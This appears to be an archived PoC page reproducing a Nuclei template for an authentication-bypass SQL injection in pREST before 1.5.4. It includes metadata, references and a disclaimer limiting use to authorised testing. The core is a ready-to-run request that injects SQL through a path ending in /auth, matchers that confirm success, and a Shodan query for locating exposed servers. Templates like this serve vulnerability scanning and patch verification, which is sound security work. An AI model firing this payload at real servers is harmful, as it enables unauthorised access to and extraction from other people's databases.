---
title: 'prest-sqli-auth-bypass: pREST < 1.5.4 - SQL Injection Via Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: prest
product: pREST
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/prest-sqli-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/vnAeThyr5tFhj2ZAVpOTxqRykDw848ioswwLtKwuPGfpBga2MSavQVscWSVF1pKtjokzPD6GNp1PPoob6wDdVL-WLSUTaujIydXpSix9Rub5K0w_otNC65XIe8TTW5SI
references:
- https://github.com/advisories/GHSA-wm25-j4gw-6vr3
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/prest-sqli-auth-bypass.yaml
- https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMPRESTPRESTCONFIG-7575314
- https://advisories.gitlab.com/golang/github.com/prest/prest/GHSA-wm25-j4gw-6vr3/
- https://vulert.com/vuln-db/go-github-com-prest-prest-146655
---

# prest-sqli-auth-bypass: pREST < 1.5.4 - SQL Injection Via Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vnAeThyr5tFhj2ZAVpOTxqRykDw848ioswwLtKwuPGfpBga2MSavQVscWSVF1pKtjokzPD6GNp1PPoob6wDdVL-WLSUTaujIydXpSix9Rub5K0w_otNC65XIe8TTW5SI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pREST
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An authentication bypass vulnerability was introduced by changing the JWT whitelist configuration to use a regex pattern, allowing unauthorized access to any path containing /auth and leading to SQL Injection.

## PoC

```yaml
id: prest-sqli-auth-bypass

info:
  name: pREST < 1.5.4 - SQL Injection Via Authentication Bypass
  author: mihail8531,iamnoooob,rootxharsh,pdresearch
  severity: critical
  description: |
    An authentication bypass vulnerability was introduced by changing the JWT whitelist configuration to use a regex pattern, allowing unauthorized access to any path containing /auth and leading to SQL Injection.
  reference:
    - https://github.com/advisories/GHSA-wm25-j4gw-6vr3
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"authorization token is empty"
  tags: sqli,prest,auth-bypass,vuln

variables:
  database: "{{database}}"

http:
  - raw:
      - |
        GET /{{database}}/information_schema".tables)s%20where%201=version()::int--/auth HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'pq: invalid input syntax for type integer: \"PostgreSQL '

      - type: word
        part: content_type
        words:
          - 'application/json'
# digest: 490a00463044022049d091d5aea46ab26080b4196d62a190daed537824c5770c63ebe308fb48954302200bfd0ba6fda446bf1791d6babbcb6e7bc32fc075af9421e7c539fe13c48dfb2c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_prest-sqli-auth-bypass-prest-1-5-4-sql-injection-via-authentication-bypass.yaml`](../../pocs/2025/2025_prest-sqli-auth-bypass-prest-1-5-4-sql-injection-via-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/prest-sqli-auth-bypass.yaml
- https://github.com/advisories/GHSA-wm25-j4gw-6vr3
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/prest-sqli-auth-bypass.yaml
- https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMPRESTPRESTCONFIG-7575314
- https://advisories.gitlab.com/golang/github.com/prest/prest/GHSA-wm25-j4gw-6vr3/
- https://vulert.com/vuln-db/go-github-com-prest-prest-146655
